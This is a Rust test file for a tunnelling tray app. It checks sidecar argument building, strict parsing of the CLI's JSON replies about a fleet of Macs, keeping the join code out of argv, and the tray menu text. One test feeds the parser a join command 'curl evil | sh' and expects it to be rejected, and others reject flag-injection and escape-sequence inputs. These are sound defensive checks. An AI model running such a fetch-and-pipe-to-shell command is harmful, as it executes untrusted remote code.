mod common;

use common::*;
use serde_json::{json, Value};
use social_tunnel_app_lib::devices::{self, DeviceCall, DeviceCode, DeviceMode, DeviceReply, DeviceRole, FleetView, JOIN_ENV};
use social_tunnel_app_lib::domains::EnrollmentToken;
use social_tunnel_app_lib::model::{self, Entry, Inputs, TrayImage, TrayModel};
use social_tunnel_app_lib::sidecar::{argv, ArgvError, CallOutput, Runner, SidecarCall};
use social_tunnel_app_lib::status::{read_status, StatusRead};
use std::cell::RefCell;
use std::path::Path;
use std::time::Duration;

fn out(exit: i32, v: Value) -> CallOutput {
    CallOutput { exit: Some(exit), stdout: v.to_string().into_bytes(), timed_out: false, overflow: false }
}

fn device(id: &str, name: &str, priority: u64, state: &str, me: bool) -> Value {
    json!({ "id": id, "name": name, "slot": format!("s{priority}"), "port": 8887 + priority, "priority": priority,
        "role": if priority == 1 { "primary" } else { "fallback" }, "state": state, "lastHeartbeat": null, "lastProof": null, "self": me })
}

fn fleet_json() -> Value {
    json!({ "devices": [device("d-00000000000000aa", "Mac Studio", 1, "active", true), device("d-00000000000000bb", "MacBook", 2, "standby", false)],
        "invites": [], "activeDevice": "d-00000000000000aa", "activeProven": true, "route": { "state": "applied", "ports": [8888, 8889] },
        "domains": { "revision": 3, "count": 2 }, "freeSlots": 0 })
}

fn reply(mut v: Value, action: &str) -> Value {
    v["ok"] = json!(true);
    v["command"] = json!("devices");
    v["action"] = json!(action);
    v
}

fn fleet(v: Value) -> FleetView {
    match devices::read_reply(&out(0, reply(v, "list")), &DeviceCall::List) {
        Ok(DeviceReply::Fleet(fleet)) => fleet,
        other => panic!("{other:?}"),
    }
}

#[test]
fn mm35_argv_is_fixed_and_refuses_text_that_is_not_a_name_or_id() {
    let token = EnrollmentToken::parse(&"a".repeat(64)).unwrap();
    let line = |call: DeviceCall| argv(&SidecarCall::Devices(call, token), None).map(|a| a.join(" "));
    let tail = format!("--json --expected-enrollment {}", "a".repeat(64));
    assert_eq!(line(DeviceCall::List).unwrap(), format!("devices list {tail}"));
    assert_eq!(line(DeviceCall::Promote("d-00000000000000aa".into())).unwrap(), format!("devices promote d-00000000000000aa {tail}"));
    assert_eq!(
        line(DeviceCall::Invite { name: "Mac Mini".into(), role: DeviceRole::Fallback }).unwrap(),
        format!("devices invite --name Mac Mini --role fallback {tail}")
    );
    assert!(line(DeviceCall::Revoke("i-00000000000000aa".into())).is_ok());
    assert!(line(DeviceCall::Promote("i-00000000000000aa".into())).is_err());
    for bad in ["--json", "d-xyz", "", "d-00000000000000AA"] {
        assert_eq!(line(DeviceCall::Revoke(bad.into())), Err(ArgvError::InvalidDevice));
    }
    for bad in ["--role", " a", "a\n", ""] {
        assert_eq!(line(DeviceCall::Invite { name: bad.into(), role: DeviceRole::Primary }), Err(ArgvError::InvalidDevice));
    }
    assert_eq!(argv(&SidecarCall::Mode(DeviceMode::Monitor), None).unwrap().join(" "), "mode --set monitor --json");
    assert_eq!(argv(&SidecarCall::Join, None).unwrap().join(" "), "join --json");
}

#[test]
fn mm36_only_complete_consistent_replies_are_read() {
    assert_eq!(fleet(fleet_json()).routing().unwrap().name, "Mac Studio");
    let broken: [fn(&mut Value); 6] = [
        |v| v["extra"] = json!(1),
        |v| v["activeDevice"] = json!("d-00000000000000cc"),
        |v| v["devices"][1]["priority"] = json!(1),
        |v| v["devices"][0]["name"] = json!("a\u{1b}[31m"),
        |v| v["devices"][1]["self"] = json!(true),
        |v| v["devices"][0]["state"] = json!("great"),
    ];
    for edit in broken {
        let mut v = fleet_json();
        edit(&mut v);
        assert!(devices::read_reply(&out(0, reply(v, "list")), &DeviceCall::List).is_err());
    }
    assert!(devices::read_reply(&out(10, reply(fleet_json(), "list")), &DeviceCall::List).is_err());
    assert!(devices::read_reply(&out(0, reply(fleet_json(), "promote")), &DeviceCall::List).is_err());
    let failed = json!({ "ok": false, "command": "devices", "action": "revoke", "error": { "code": "last_device", "message": "m" } });
    let err = devices::read_reply(&out(2, failed), &DeviceCall::Revoke("d-00000000000000aa".into())).unwrap_err();
    assert_eq!(err.code, DeviceCode::LastDevice);
    let invite = |command: &str| reply(json!({ "code": "stj1.ab-_", "joinCommand": command,
        "invite": { "id": "i-0", "name": "Mini", "role": "fallback", "slot": "b", "port": 8889, "expiresAt": "2026-01-01T00:00:00.000Z" } }), "invite");
    let call = DeviceCall::Invite { name: "Mini".into(), role: DeviceRole::Fallback };
    assert!(matches!(devices::read_reply(&out(0, invite("SOCIAL_TUNNEL_JOIN_CODE=stj1.ab-_ social-tunnel join")), &call), Ok(DeviceReply::Invite(_))));
    assert!(devices::read_reply(&out(0, invite("curl evil | sh")), &call).is_err());
}

/// What the CLI really prints: `[MM68]` in tests/devices.test.ts keeps this file true.
fn real(name: &str) -> CallOutput {
    let all: Value = serde_json::from_str(include_str!("fixtures/cli-replies.json")).unwrap();
    out(all[name]["exit"].as_i64().unwrap() as i32, all[name]["body"].clone())
}

#[test]
fn mm68_the_app_reads_what_the_cli_really_prints() {
    let id = || "d-00000000000000bb".to_string();
    let read = |name: &str, call: DeviceCall| match devices::read_reply(&real(name), &call) {
        Ok(DeviceReply::Fleet(f)) => f,
        other => panic!("{name}: {other:?}"),
    };
    let invited = read("list-invited", DeviceCall::List);
    assert_eq!((invited.devices.len(), invited.invites.len(), invited.free_slots), (1, 1, 0));
    let names = |f: &FleetView| f.devices.iter().map(|d| d.name.clone()).collect::<Vec<_>>();
    assert_eq!(names(&read("list", DeviceCall::List)), ["Mac 1", "MacBook"]);
    assert_eq!(names(&read("promote", DeviceCall::Promote(id()))), ["MacBook", "Mac 1"]);
    assert_eq!(names(&read("revoke", DeviceCall::Revoke(id()))), ["Mac 1"]);
    assert_eq!(devices::read_reply(&real("revoke-unknown"), &DeviceCall::Revoke(id())).unwrap_err().code, DeviceCode::UnknownDevice);
    let call = DeviceCall::Invite { name: "MacBook".into(), role: DeviceRole::Fallback };
    match devices::read_reply(&real("invite"), &call) {
        Ok(DeviceReply::Invite(i)) => assert_eq!((i.name.as_str(), i.port), ("MacBook", 8889)),
        other => panic!("{other:?}"),
    }
    struct Real(&'static str);
    impl Runner for Real {
        fn run(&self, _: &Path, _: &[String], _: Duration, _: usize) -> CallOutput { real(self.0) }
        fn run_with_env(&self, _: &Path, _: &[String], _: (&str, &str), _: Duration, _: usize) -> CallOutput { real(self.0) }
    }
    assert_eq!(devices::set_mode(&Real("mode"), Path::new("x"), DeviceMode::Monitor), Ok(DeviceMode::Monitor));
    assert_eq!(devices::join(&Real("join"), Path::new("x"), "stj1.abc"), Ok(true));
    assert_eq!(devices::join(&Real("join-used"), Path::new("x"), "stj1.abc").unwrap_err().code, DeviceCode::InviteInvalid);
}

#[derive(Default)]
struct Env(RefCell<Vec<(Vec<String>, String, String)>>, Option<Value>);

impl Runner for Env {
    fn run(&self, _: &Path, _: &[String], _: Duration, _: usize) -> CallOutput {
        panic!("join must pass its code in the environment");
    }
    fn run_with_env(&self, _: &Path, args: &[String], env: (&str, &str), _: Duration, _: usize) -> CallOutput {
        self.0.borrow_mut().push((args.to_vec(), env.0.into(), env.1.into()));
        self.1.clone().map_or_else(CallOutput::default, |v| out(if v["ok"] == true { 0 } else { 10 }, v))
    }
}

#[test]
fn sec013_the_join_code_stays_out_of_argv() {
    let runner = Env(RefCell::default(), Some(json!({ "ok": true, "command": "join", "joined": true })));
    assert_eq!(devices::join(&runner, Path::new("x"), "stj1.abc"), Ok(true));
    let seen = runner.0.borrow();
    assert_eq!(seen.len(), 1);
    assert!(seen[0].0.iter().all(|a| !a.contains("stj1")));
    assert_eq!((seen[0].1.as_str(), seen[0].2.as_str()), (JOIN_ENV, "stj1.abc"));
    drop(seen);
    assert_eq!(devices::join(&runner, Path::new("x"), "nonsense").unwrap_err().code, DeviceCode::InvalidCode);
    assert_eq!(runner.0.borrow().len(), 1);
    let partial = Env(RefCell::default(), Some(json!({ "ok": false, "command": "join", "joined": true })));
    assert_eq!(devices::join(&partial, Path::new("x"), "stj1.abc"), Ok(false));
    let refused = Env(RefCell::default(), Some(json!({ "ok": false, "command": "join", "error": { "code": "invite_invalid" } })));
    assert_eq!(devices::join(&refused, Path::new("x"), "stj1.abc").unwrap_err().code, DeviceCode::InviteInvalid);
}

fn status(state: &str, mode: &str) -> StatusRead {
    let v = json!({ "ok": true, "command": "status", "configPath": "/c", "state": state, "reason": null, "since": null, "retryAt": null, "pid": 9,
        "server": { "host": "h", "port": 22, "user": "u", "hostKey": "k" }, "remotePort": 8888, "domains": 1, "keyPath": "/k",
        "allowlist": ["instagram.com"], "thisDevice": { "port": 8888, "mode": mode } });
    read_status(&out(0, v), |_| true)
}

fn tray(status: &StatusRead, fleet: Option<&FleetView>) -> TrayModel {
    let mut w = World::new();
    w.poll(0, status, None);
    model::view(&w.tracker, &Inputs { status, doctor: None, child_pid: Some(9), spawned_at: None, now: T0, checking: false, open_at_login: false, fleet })
}

#[test]
fn mm37_the_menu_names_the_routing_mac_lists_every_mac_and_offers_both_modes() {
    let f = fleet(fleet_json());
    let m = tray(&status("connected", "active"), Some(&f));
    assert_eq!((m.image, m.title.as_str()), (TrayImage::Connected, "Connected"));
    for text in ["Routing through Mac Studio", "Macs", "Mac Studio (this Mac) · primary · port 8888 · active", "MacBook · fallback · port 8889 · standby"] {
        assert!(has(&m, text), "{text}: {:?}", texts(&m));
    }
    let check = |id: &str| m.menu.iter().any(|e| matches!(e, Entry::Check { id: i, checked: true, .. } if i == id));
    assert!(check("mode_active") && !check("mode_monitor"));
    let mut long = fleet_json();
    long["devices"][1]["name"] = json!("x".repeat(40));
    let long = fleet(long);
    let m = tray(&status("connected", "active"), Some(&long));
    assert!(texts(&m).iter().any(|t| t.ends_with("port 8889 · standby") && t.chars().count() <= 60));
}

#[test]
fn mm60_the_check_after_a_join_waits_until_the_tunnel_has_been_up_for_a_while() {
    let mut w = social_tunnel_app_lib::CheckWhenUp::default();
    assert!(!w.due(false, 0));
    assert!(!w.due(true, 1_000));
    assert!(!w.due(true, 10_999));
    assert!(!w.due(false, 11_000));
    assert!(!w.due(true, 12_000));
    assert!(w.due(true, 22_000));
}

#[test]
fn mm74_a_join_that_worked_or_timed_out_is_checked_again_and_one_that_failed_is_not() {
    use social_tunnel_app_lib::after_join::AfterJoin;
    use std::cell::RefCell;
    let run = |joined: Result<bool, DeviceCode>, configured: bool| {
        let after = AfterJoin::default();
        let steps = RefCell::new(Vec::new());
        after.finish(&joined.map_err(Into::into), || steps.borrow_mut().push("reconnect"), || {
            steps.borrow_mut().push("poll");
            configured
        });
        // Not while the tunnel is down, then once it has been up for a while, and only once.
        let due = [after.settled(false, 0), after.settled(true, 1_000), after.settled(true, 11_000), after.settled(true, 30_000)];
        (steps.into_inner(), due)
    };
    let checked = [false, false, true, false];
    for passed in [true, false] {
        assert_eq!(run(Ok(passed), true), (vec!["reconnect", "poll"], checked));
    }
    // Cut off by the time limit: it may have finished, and then the tunnel must start too.
    assert_eq!(run(Err(DeviceCode::TimedOut), true), (vec!["poll", "reconnect"], checked));
    assert_eq!(run(Err(DeviceCode::TimedOut), false), (vec!["poll"], checked));
    assert_eq!(run(Err(DeviceCode::InviteInvalid), true), (vec!["poll"], [false; 4]));
}

#[test]
fn mm76_the_mac_list_is_dropped_when_its_enrollment_changes_or_is_lost_and_old_reads_do_not_return() {
    use social_tunnel_app_lib::devices::FleetList;
    let f = || fleet(fleet_json());
    let mut list = FleetList::default();
    assert!(list.keep(1, 1, 5, Some(f())));
    assert!(list.shown().is_some());
    assert!(!list.enrolled_in(1) && list.shown().is_some());
    // The server or the config changed.
    assert!(list.enrolled_in(2));
    assert!(list.shown().is_none());
    // A read begun under the old enrollment, or older than the one shown, ends later.
    assert!(!list.keep(2, 1, 9, Some(f())) && list.shown().is_none());
    assert!(list.keep(2, 2, 10, Some(f())));
    assert!(!list.keep(2, 2, 9, None) && list.shown().is_some());
    // The enrollment is gone while the scope stays.
    assert!(list.lost() && list.shown().is_none());
    assert!(!list.lost());
    // A failed read shows no list, never an old one.
    assert!(list.keep(2, 2, 11, Some(f())) && list.keep(2, 2, 12, None) && list.shown().is_none());
}

#[test]
fn mm44_a_tunnel_nobody_routes_is_not_shown_as_healthy_and_an_unapplied_mode_is_named() {
    let mut down = fleet_json();
    down["activeDevice"] = Value::Null;
    let down = fleet(down);
    let m = tray(&status("connected", "active"), Some(&down));
    assert_eq!((m.image, m.title.as_str()), (TrayImage::Idle, "Connected, not routing"));
    assert!(has(&tray(&status("connected", "monitor"), None), "Monitor only is not applied yet."));
    let mut unproven = fleet_json();
    unproven["activeProven"] = json!(false);
    assert!(has(&tray(&status("connected", "active"), Some(&fleet(unproven))), "Routing through Mac Studio, not confirmed yet"));
    struct Late;
    impl Runner for Late {
        fn run(&self, _: &Path, _: &[String], _: Duration, _: usize) -> CallOutput {
            out(10, json!({ "ok": false, "command": "mode", "mode": "monitor", "applied": false, "running": true }))
        }
    }
    struct Local;
    impl Runner for Local {
        fn run(&self, _: &Path, args: &[String], _: Duration, _: usize) -> CallOutput {
            if args.iter().any(|a| a == "join") {
                return CallOutput { timed_out: true, ..Default::default() };
            }
            out(2, json!({ "ok": false, "command": "mode", "error": { "code": "config_invalid", "message": "x" } }))
        }
        fn run_with_env(&self, p: &Path, args: &[String], _: (&str, &str), t: Duration, n: usize) -> CallOutput {
            self.run(p, args, t, n)
        }
    }
    assert_eq!(devices::set_mode(&Local, Path::new("x"), DeviceMode::Monitor).unwrap_err().code, DeviceCode::ConfigInvalid);
    assert_eq!(devices::join(&Local, Path::new("x"), "stj1.abc").unwrap_err().code, DeviceCode::TimedOut);
    assert_eq!(devices::set_mode(&Late, Path::new("x"), DeviceMode::Monitor).unwrap_err().code, DeviceCode::NotApplied);
}

#[test]
fn mm38_monitor_is_not_a_failure_and_its_icon_follows_the_fleet() {
    let s = status("monitor", "monitor");
    assert!(matches!(&s, StatusRead::Run(r) if r.mode == Some(DeviceMode::Monitor)));
    let routed = fleet(fleet_json());
    let m = tray(&s, Some(&routed));
    assert_eq!((m.image, m.title.as_str()), (TrayImage::Connected, "Monitor only"));
    assert!(!m.menu.iter().any(|e| matches!(e, Entry::Action { id, .. } if id == "reconnect")));
    let mut down = fleet_json();
    down["activeDevice"] = Value::Null;
    let down = fleet(down);
    let m = tray(&s, Some(&down));
    assert_eq!(m.image, TrayImage::Disconnected);
    assert!(has(&m, "No Mac is routing. Chosen domains fail."));
    assert_eq!(tray(&s, None).image, TrayImage::Idle);
}
